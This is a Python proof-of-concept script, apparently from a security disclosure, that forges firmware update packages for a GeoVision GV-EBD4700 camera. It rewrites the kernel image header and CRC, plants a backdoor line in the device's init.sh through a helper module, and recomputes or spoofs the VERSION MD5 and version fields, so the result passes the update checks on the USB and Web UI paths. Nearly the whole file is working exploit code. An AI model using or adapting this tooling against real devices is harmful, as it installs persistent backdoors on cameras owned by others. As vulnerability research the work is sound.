#!/usr/bin/env python3
"""Build the attacker's removable-medium contents for GeoVision GV-EBD4700 (B04-10).

usage: forge_package.py <vendor package dir> <rootfs> <out dir> <stale|recompute>

Files written to <out dir> (they are what an attacker puts in the root of the medium that
/etc/init.d/S30ambrwfs mounts at /mnt):
  B0410_usb.bin     tar.gz, only needs a name containing "usb.bin" (update_usb line 7)
  HCM_uimage.bin    tar.gz with VERSION and uimage.bin   (update_usb line 16, "tar xzvf ... -C /tmp")
  HCM_program.bin   tar.gz with program.bin              (update_usb line 15, "tar xzvf ... -C /tmp")
The images are attacker-modified:
  uimage.bin   vendor kernel, uImage header name replaced and header CRC32 recomputed
  program.bin  vendor UBI/UBIFS volume with the backdoor line in /program/bin/init.sh
VERSION is the vendor file; <stale> keeps the vendor MD5 lines, <recompute> replaces them
with the MD5 of the modified images (the attacker's only extra step).
"""
import gzip
import hashlib
import io
import struct
import subprocess
import sys
import tarfile
import zlib
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import forge_program_bin as fp  # noqa: E402

pkg, rootfs, out, mode = Path(sys.argv[1]), Path(sys.argv[2]), Path(sys.argv[3]), sys.argv[4]
assert mode in ("stale", "recompute")
out.mkdir(parents=True, exist_ok=True)


def md5(b):
    return hashlib.md5(b).hexdigest()


def tgz(path, members):
    """deterministic tar.gz (fixed mtime, uid/gid 0, root directory omitted)"""
    with open(path, "wb") as f:
        with gzip.GzipFile(filename="", mode="wb", fileobj=f, mtime=0) as gz:
            with tarfile.open(fileobj=gz, mode="w", format=tarfile.GNU_FORMAT) as t:
                for name, data in members:
                    ti = tarfile.TarInfo(name)
                    ti.size = len(data)
                    ti.mtime = 0
                    ti.uid = ti.gid = 0
                    ti.mode = 0o644
                    t.addfile(ti, io.BytesIO(data))


# --- uimage.bin: keep the vendor kernel payload, change the uImage header -------------
ui = bytearray((pkg / "uimage.bin").read_bytes())
assert ui[:4] == b"\x27\x05\x19\x56" and struct.unpack(">I", ui[4:8])[0] == zlib.crc32(ui[:4] + b"\0" * 4 + ui[8:64])
NAME = "B04-10 forged kernel image"
assert len(NAME.encode()) <= 31
ui[32:64] = NAME.encode().ljust(32, b"\0")
ui[4:8] = struct.pack(">I", zlib.crc32(ui[:4] + b"\0" * 4 + ui[8:64]))
uimage = bytes(ui)
size = struct.unpack(">I", ui[12:16])[0]
assert struct.unpack(">I", ui[24:28])[0] == zlib.crc32(ui[64:64 + size]), "data CRC still valid"

# --- program.bin: backdoored rootfs volume ---------------------------------------------
prog, info = fp.forge((pkg / "program.bin").read_bytes(), (rootfs / "program/bin/init.sh").read_bytes(),
                      verbose=False)
forged_line = info["line"].rstrip(b"\n").decode()

# --- VERSION: vendor text, MD5 lines recomputed ------------------------------------------
lines = (pkg / "VERSION").read_text().split("\n")
out_lines = []
NEW_OUT_VER = "IPC_G6102-B5025P99D9999C99L99"      # != device version, so update_usb line 35 does not exit
# update_move compares the device's /program/factory/interversion with the VER_COMP token of the
# program.bin line; the attacker simply writes the device's current inner version there
INNER_VER = (rootfs / "program/factory/interversion").read_text().strip()
for ln in lines:
    parts = ln.split()
    if len(parts) == 6 and parts[0] == "VER_COMP":
        if parts[5] == "program.bin":
            parts[1] = INNER_VER
        if mode == "recompute":
            parts[4] = {"uimage.bin": md5(uimage), "program.bin": md5(prog)}[parts[5]]
        ln = "VER_COMP %-30s VER_NEW %-30s %s   %s" % (parts[1], parts[3], parts[4], parts[5])
    elif len(parts) >= 2 and parts[0] == "SOFT_OUT_VER":
        ln = ln.replace(parts[1], NEW_OUT_VER, 1)
    out_lines.append(ln)
version = "\n".join(out_lines).encode()

tgz(out / "B0410_usb.bin", [("B04-10-PoC-marker.txt", b"any file whose name contains usb.bin\n")])
tgz(out / "HCM_uimage.bin", [("VERSION", version), ("uimage.bin", uimage)])
tgz(out / "HCM_program.bin", [("program.bin", prog)])

# --- the same images as a store-mode zip, the container the Web UI upload path hands to update_move
import zipfile  # noqa: E402

out.mkdir(parents=True, exist_ok=True)
(out / "webpkg").mkdir(exist_ok=True)
with zipfile.ZipFile(out / "webpkg" / "A02-GV-EBD4700_PoC.zip", "w", compression=zipfile.ZIP_STORED) as z:
    for name, data in (("VERSION", version), ("uimage.bin", uimage), ("program.bin", prog)):
        zi = zipfile.ZipInfo(name, date_time=(2026, 10, 13, 8, 5, 16))
        zi.compress_type = zipfile.ZIP_STORED
        zi.external_attr = 0o644 << 16
        z.writestr(zi, data)

print("forged uimage.bin  md5 %s (vendor %s) uImage name %r" % (
    md5(uimage), md5((pkg / "uimage.bin").read_bytes()), NAME))
print("forged program.bin md5 %s (vendor %s) backdoor line in /program/bin/init.sh: %r" % (
    md5(prog), md5((pkg / "program.bin").read_bytes()), forged_line))
print("VERSION MD5 lines (%s):" % mode)
for ln in version.decode().split("\n"):
    if ln.startswith("VER_COMP") or ln.startswith("SOFT_OUT_VER"):
        print("   " + ln)
